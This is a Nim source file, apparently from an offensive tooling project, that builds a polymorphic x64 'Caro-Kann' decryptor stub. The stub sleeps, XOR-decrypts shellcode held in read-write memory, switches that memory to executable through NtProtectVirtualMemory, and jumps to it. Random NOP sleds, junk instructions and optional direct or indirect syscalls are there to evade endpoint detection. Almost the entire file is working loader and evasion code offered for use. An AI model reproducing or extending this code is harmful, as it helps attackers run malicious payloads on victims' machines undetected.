#═══════════════════════════════════════════════════════════════
# CARO-KANN XOR2: Inline Nim-Based Stub Generator
#═══════════════════════════════════════════════════════════════
#
# Implements a Nim-based Caro-Kann stub with XOR encryption
# Compatible with module stomping and all execution methods
#
# Two-stage approach:
#   1. RW memory region: XOR-encrypted shellcode
#   2. RX memory region: Decryptor stub (~106 bytes)
#
# Stub flow: Sleep → XOR decrypt → RW→RX → Jump to shellcode
#═══════════════════════════════════════════════════════════════

import strformat
import std/random

when USE_CARO_INLINE:
  #═══════════════════════════════════════════════════════════════
  # XOR32 ENCRYPTION (DWORD-aligned like reference implementation)
  #═══════════════════════════════════════════════════════════════

  proc xorEncrypt32*(data: seq[byte], key: uint32): seq[byte] =
    ## XOR encrypt data with 32-bit key (DWORD-aligned)
    ## Matches the encryption used in resources/Caro-Kann/Encrypt.cpp
    result = data  # Copy input

    # Process DWORD-aligned portion (4 bytes at a time)
    let numDwords = data.len div 4
    for i in 0..<numDwords:
      let offset = i * 4
      var dword: uint32
      # Read 4 bytes as DWORD (little-endian)
      dword = uint32(data[offset]) or
              (uint32(data[offset + 1]) shl 8) or
              (uint32(data[offset + 2]) shl 16) or
              (uint32(data[offset + 3]) shl 24)

      # XOR with key
      dword = dword xor key

      # Write back (little-endian)
      result[offset] = byte(dword and 0xFF)
      result[offset + 1] = byte((dword shr 8) and 0xFF)
      result[offset + 2] = byte((dword shr 16) and 0xFF)
      result[offset + 3] = byte((dword shr 24) and 0xFF)

    # Handle remaining bytes (< 4 bytes at end)
    let remainder = data.len mod 4
    if remainder > 0:
      let remainderStart = numDwords * 4
      for i in 0..<remainder:
        let keyByte = byte((key shr (i * 8)) and 0xFF)
        result[remainderStart + i] = data[remainderStart + i] xor keyByte

    when defined(VERBOSE):
      echo &"[+] XOR32 encrypted {data.len} bytes with key 0x{key:08X}"

  #═══════════════════════════════════════════════════════════════
  # ASSEMBLY STUB GENERATION
  #═══════════════════════════════════════════════════════════════

  proc toBytes64(val: uint64): array[8, byte] =
    ## Convert uint64 to little-endian byte array
    result[0] = byte(val and 0xFF)
    result[1] = byte((val shr 8) and 0xFF)
    result[2] = byte((val shr 16) and 0xFF)
    result[3] = byte((val shr 24) and 0xFF)
    result[4] = byte((val shr 32) and 0xFF)
    result[5] = byte((val shr 40) and 0xFF)
    result[6] = byte((val shr 48) and 0xFF)
    result[7] = byte((val shr 56) and 0xFF)

  proc toBytes32(val: uint32): array[4, byte] =
    ## Convert uint32 to little-endian byte array
    result[0] = byte(val and 0xFF)
    result[1] = byte((val shr 8) and 0xFF)
    result[2] = byte((val shr 16) and 0xFF)
    result[3] = byte((val shr 24) and 0xFF)

  #═══════════════════════════════════════════════════════════════
  # POLYMORPHIC CODE GENERATORS
  #═══════════════════════════════════════════════════════════════

  proc generateNopSled(minLen: int = 1, maxLen: int = 8): seq[byte] =
    ## Generate random NOP sled using various single-byte and multi-byte NOPs
    let length = rand(minLen..maxLen)
    result = newSeq[byte]()

    const nopVariants = [
      @[0x90'u8],                      # nop
      @[0x66'u8, 0x90],                # xchg ax, ax (2-byte NOP)
      @[0x0F'u8, 0x1F, 0x00],          # nop dword ptr [rax] (3-byte NOP)
      @[0x0F'u8, 0x1F, 0x40, 0x00],    # nop dword ptr [rax+0] (4-byte NOP)
      @[0x66'u8, 0x0F, 0x1F, 0x44, 0x00, 0x00]  # nop word ptr [rax+rax+0] (6-byte NOP)
    ]

    var bytesAdded = 0
    while bytesAdded < length:
      let variant = nopVariants[rand(0..<nopVariants.len)]
      if bytesAdded + variant.len <= length:
        result.add(variant)
        bytesAdded += variant.len
      else:
        # Fill remaining with single-byte NOP
        result.add(0x90'u8)
        bytesAdded += 1

  proc generateGarbageInstructions(): seq[byte] =
    ## Generate random garbage instructions that don't affect execution
    ## Uses scratch registers or operations that cancel out
    result = newSeq[byte]()

    const garbageOps = [
      @[0x90'u8],                           # nop
      @[0x50'u8, 0x58],                     # push rax; pop rax
      @[0x51'u8, 0x59],                     # push rcx; pop rcx
      @[0x48'u8, 0x31, 0xC0, 0x48, 0x31, 0xC0],  # xor rax,rax; xor rax,rax (cancel)
      @[0x48'u8, 0x89, 0xC0],               # mov rax, rax (no-op)
      @[0x48'u8, 0x87, 0xC0],               # xchg rax, rax
      @[0x48'u8, 0x85, 0xC0],               # test rax, rax
      @[0x66'u8, 0x66, 0x90]                # Double prefix NOP
    ]

    let numOps = rand(1..3)
    for i in 0..<numOps:
      result.add(garbageOps[rand(0..<garbageOps.len)])

  proc randomStackFrameSize(): byte =
    ## Generate random stack frame size (must be 16-byte aligned after adjustment)
    ## Returns size in range 0x60-0xA0 (96-160 bytes)
    const validSizes = [0x60'u8, 0x70, 0x80, 0x90, 0xA0]
    return validSizes[rand(0..<validSizes.len)]

  proc generateCaroKannStub*(
    shellcodeAddr: pointer,
    shellcodeSize: int,
    xorKey: uint32,
    sleepTime: DWORD,
    sleepAddr: pointer,
    ntProtectAddr: pointer,
    useCoEWrapper: bool = false,
    jumpAddr: pointer = nil
  ): seq[byte] =
    ## Generate x64 assembly stub for Caro-Kann XOR decryption
    ##
    ## Stub logic:
    ##   1. Stack alignment prologue (save state, align to 16 bytes)
    ##   2. Sleep(sleepTime)
    ##   3. XOR decrypt shellcode in-place
    ##   4. NtProtectVirtualMemory(RW → RX)
    ##   5. Stack restoration epilogue
    ##   6. Jump to decrypted shellcode

    var stub: seq[byte] = @[]

    # Initialize RNG with microsecond precision for polymorphism
    randomize()

    #-------------------------------------------------------------------
    # POLYMORPHIC ENTRY: Random NOP sled (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateNopSled(1, 6))

    #-------------------------------------------------------------------
    # PROLOGUE: Stack alignment (critical for DLL entry points)
    #-------------------------------------------------------------------
    # push rdi
    stub.add(0x57'u8)

    # mov rdi, rsp (save stack pointer)
    stub.add([0x48'u8, 0x89, 0xE7])

    # and rsp, -0x10 (16-byte align)
    stub.add([0x48'u8, 0x83, 0xE4, 0xF0])

    # sub rsp, <size> (allocate shadow space + locals)
    when USE_FIBERS_MANUAL:
      const stackSize = 0x60'u8  # Fixed size for manual fibers (deterministic)
    else:
      let stackSize = randomStackFrameSize()  # Random for polymorphism
    stub.add([0x48'u8, 0x83, 0xEC, stackSize])

    #-------------------------------------------------------------------
    # SLEEP CALL
    #-------------------------------------------------------------------
    # mov rcx, sleepTime (1st arg)
    stub.add(0x48'u8)
    stub.add(0xB9'u8)
    stub.add(toBytes32(uint32(sleepTime)))
    stub.add([0x00'u8, 0x00, 0x00, 0x00])  # Pad to 8 bytes

    # mov rax, sleepAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    stub.add(toBytes64(cast[uint64](sleepAddr)))

    # call rax
    stub.add([0xFF'u8, 0xD0])

    #-------------------------------------------------------------------
    # POLYMORPHIC: Garbage instructions after Sleep (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateGarbageInstructions())

    #-------------------------------------------------------------------
    # XOR DECRYPT LOOP
    #-------------------------------------------------------------------
    # mov rsi, shellcodeAddr (source pointer)
    stub.add(0x48'u8)
    stub.add(0xBE'u8)
    stub.add(toBytes64(cast[uint64](shellcodeAddr)))

    # mov rcx, shellcodeSize (counter in bytes)
    stub.add(0x48'u8)
    stub.add(0xB9'u8)
    stub.add(toBytes64(uint64(shellcodeSize)))

    # mov edx, xorKey (XOR key)
    stub.add(0xBA'u8)
    stub.add(toBytes32(xorKey))

    # shr rcx, 2 (convert byte count to DWORD count)
    stub.add([0x48'u8, 0xC1, 0xE9, 0x02])

    # test rcx, rcx (check if zero DWORDs)
    stub.add([0x48'u8, 0x85, 0xC9])

    # jz skip_xor (if zero, skip loop)
    stub.add([0x74'u8, 0x0C])  # Jump 12 bytes ahead

    # xor_loop:
    # lodsd (load DWORD from [rsi] into eax, increment rsi)
    stub.add(0xAD'u8)

    # xor eax, edx (decrypt)
    stub.add([0x31'u8, 0xD0])

    # mov [rsi-4], eax (write back)
    stub.add([0x89'u8, 0x46, 0xFC])

    # dec rcx
    stub.add([0x48'u8, 0xFF, 0xC9])

    # jnz xor_loop (loop if not zero)
    stub.add([0x75'u8, 0xF5])  # Jump back -11 bytes

    # skip_xor:

    #-------------------------------------------------------------------
    # POLYMORPHIC: Random NOP sled after decrypt (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateNopSled(2, 10))

    #-------------------------------------------------------------------
    # NTPROTECTVIRTUALMEMORY CALL (RW → RX)
    #-------------------------------------------------------------------
    # NtProtectVirtualMemory(ProcessHandle, &BaseAddress, &Size, NewProtect, &OldProtect)
    # x64 calling convention: rcx, rdx, r8, r9, [stack]

    # Store shellcode address on stack at [rsp+0x28]
    stub.add([0x48'u8, 0xB8])
    stub.add(toBytes64(cast[uint64](shellcodeAddr)))
    stub.add([0x48'u8, 0x89, 0x44, 0x24, 0x28])

    # Store size on stack at [rsp+0x30]
    stub.add([0x48'u8, 0xC7, 0x44, 0x24, 0x30])
    stub.add(toBytes32(uint32(shellcodeSize)))

    # Arg 1 (rcx): ProcessHandle = -1
    stub.add([0x48'u8, 0xC7, 0xC1])
    stub.add([0xFF'u8, 0xFF, 0xFF, 0xFF])

    # Arg 2 (rdx): &BaseAddress
    stub.add([0x48'u8, 0x8D, 0x54, 0x24, 0x28])

    # Arg 3 (r8): &Size
    stub.add([0x4C'u8, 0x8D, 0x44, 0x24, 0x30])

    # Arg 4 (r9): NewProtect = PAGE_EXECUTE_READ (0x20)
    stub.add([0x41'u8, 0xB9])
    stub.add(toBytes32(0x20'u32))

    # Arg 5 (stack at [rsp+0x20]): &OldProtect
    # lea rax, [rsp+0x38] (point to old protect storage)
    stub.add([0x48'u8, 0x8D, 0x44, 0x24, 0x38])
    # mov [rsp+0x20], rax (store pointer at 5th arg position)
    stub.add([0x48'u8, 0x89, 0x44, 0x24, 0x20])

    # mov rax, ntProtectAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    stub.add(toBytes64(cast[uint64](ntProtectAddr)))

    # call rax
    stub.add([0xFF'u8, 0xD0])

    #-------------------------------------------------------------------
    # POLYMORPHIC: Garbage instructions before epilogue (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateGarbageInstructions())

    #-------------------------------------------------------------------
    # EPILOGUE: Stack restoration
    #-------------------------------------------------------------------
    # mov rsp, rdi (restore stack pointer)
    stub.add([0x48'u8, 0x89, 0xFC])

    # pop rdi (restore rdi)
    stub.add(0x5F'u8)

    #-------------------------------------------------------------------
    # JUMP TO SHELLCODE (one-way trip, no return)
    #-------------------------------------------------------------------
    # mov rax, shellcodeAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    # Determine jump target: separate wrapper address or shellcode directly
    let actualJumpAddr = if jumpAddr != nil: jumpAddr else: shellcodeAddr
    stub.add(toBytes64(cast[uint64](actualJumpAddr)))

    # CoE wrapper or polymorphic jump
    # Note: If jumpAddr is provided (external wrapper), don't add inline CoE
    if useCoEWrapper and jumpAddr == nil:
      # CoE (Continuation of Execution): Call shellcode then infinite loop
      # Only use inline CoE if no external wrapper is provided
      stub.add([0xFF'u8, 0xD0])  # call rax (shellcode returns to us)
      stub.add([0xEB'u8, 0xFE])  # jmp $ (infinite loop - prevents crash)
    else:
      # POLYMORPHIC: Randomly choose jump method (fixed for manual fibers)
      when USE_FIBERS_MANUAL:
        # Manual fibers: Always use jmp (push/ret unstable with manual stack)
        stub.add([0xFF'u8, 0xE0])  # jmp rax
      else:
        # Normal: Randomly choose for polymorphism
        if rand(0..1) == 0:
          # jmp rax (2 bytes)
          stub.add([0xFF'u8, 0xE0])
        else:
          # push rax; ret (2 bytes - functionally equivalent)
          stub.add([0x50'u8, 0xC3])

    when defined(VERBOSE):
      echo &"[+] Generated polymorphic Caro-Kann stub: {stub.len} bytes"
      echo &"    Shellcode: 0x{cast[uint64](shellcodeAddr):X}"
      echo &"    Size: {shellcodeSize} bytes"
      echo &"    XOR key: 0x{xorKey:08X}"
      echo &"    Sleep: {sleepTime}ms"
      echo &"    Stack frame: 0x{stackSize:02X} bytes"

    return stub

  #═══════════════════════════════════════════════════════════════
  # HIGH-LEVEL SETUP FUNCTION
  #═══════════════════════════════════════════════════════════════

  proc setupCaroKannXor2*(
    shellcode: seq[byte],
    xorKey: uint32,
    sleepTime: DWORD = 10000
  ): (pointer, int) =
    ## Setup Caro-Kann XOR2 two-stage execution
    ##
    ## Returns: (stub_address, stub_size)
    ##
    ## The caller should execute the stub address directly.
    ## The stub will decrypt the shellcode and jump to it.

    when defined(VERBOSE):
      echo "[*] Setting up Caro-Kann Inline (polymorphic)..."
      echo &"    Shellcode size: {shellcode.len} bytes"
      echo &"    XOR key: 0x{xorKey:08X}"
      echo &"    Sleep time: {sleepTime}ms"

    # 1. XOR encrypt the shellcode
    let encrypted = xorEncrypt32(shellcode, xorKey)

    # 2. Allocate RW memory for encrypted shellcode
    var rwMem: pointer
    var rwSize = SIZE_T(encrypted.len)

    # Declare status once for syscalls (used in multiple when blocks)
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var status: NTSTATUS

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      status = NtAllocateVirtualMemory(
        GetCurrentProcess(),
        addr rwMem,
        0,
        addr rwSize,
        MEM_COMMIT or MEM_RESERVE,
        PAGE_READWRITE
      )
      if status != 0:
        when defined(VERBOSE):
          echo &"[-] NtAllocateVirtualMemory failed for RW region: 0x{status:X}"
        return (nil, 0)
    else:
      rwMem = VirtualAlloc(nil, rwSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if rwMem == nil:
        when defined(VERBOSE):
          echo "[-] VirtualAlloc failed for RW region"
        return (nil, 0)

    # Copy encrypted shellcode to RW memory
    copyMem(rwMem, unsafeAddr encrypted[0], encrypted.len)

    when defined(VERBOSE):
      echo &"[+] Allocated RW memory at 0x{cast[uint64](rwMem):X}"

    # 3. Get function addresses for stub
    let sleepAddr = cast[pointer](Sleep)

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      let ntProtectAddr = cast[pointer](NtProtectVirtualMemory)
    else:
      # Fallback to VirtualProtect wrapper (shouldn't happen with syscalls)
      let ntProtectAddr = cast[pointer](VirtualProtect)

    # 4. Generate decryptor stub
    let stub = generateCaroKannStub(
      shellcodeAddr = rwMem,
      shellcodeSize = encrypted.len,
      xorKey = xorKey,
      sleepTime = sleepTime,
      sleepAddr = sleepAddr,
      ntProtectAddr = ntProtectAddr
    )

    # 5. Allocate RX memory for stub
    var rxMem: pointer
    var rxSize = SIZE_T(stub.len)

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      status = NtAllocateVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        0,
        addr rxSize,
        MEM_COMMIT or MEM_RESERVE,
        PAGE_EXECUTE_READ
      )
      if status != 0:
        when defined(VERBOSE):
          echo &"[-] NtAllocateVirtualMemory failed for RX region: 0x{status:X}"
        return (nil, 0)
    else:
      rxMem = VirtualAlloc(nil, rxSize, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
      if rxMem == nil:
        when defined(VERBOSE):
          echo "[-] VirtualAlloc failed for RX region"
        return (nil, 0)

    # Copy stub to RX memory
    # Temporarily change to RW to write stub
    var oldProtect: DWORD
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var tempSize = rxSize
      status = NtProtectVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        addr tempSize,
        PAGE_READWRITE,
        addr oldProtect
      )
    else:
      discard VirtualProtect(rxMem, rxSize, PAGE_READWRITE, addr oldProtect)

    copyMem(rxMem, unsafeAddr stub[0], stub.len)

    # Change back to RX
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var finalSize = rxSize
      status = NtProtectVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        addr finalSize,
        PAGE_EXECUTE_READ,
        addr oldProtect
      )
    else:
      discard VirtualProtect(rxMem, rxSize, PAGE_EXECUTE_READ, addr oldProtect)

    when defined(VERBOSE):
      echo &"[+] Allocated RX memory at 0x{cast[uint64](rxMem):X}"
      echo &"[+] Polymorphic stub size: {stub.len} bytes"
      echo "[+] Caro-Kann Inline setup complete"
      echo &"[+] Execute stub at 0x{cast[uint64](rxMem):X}"

    return (rxMem, stub.len)
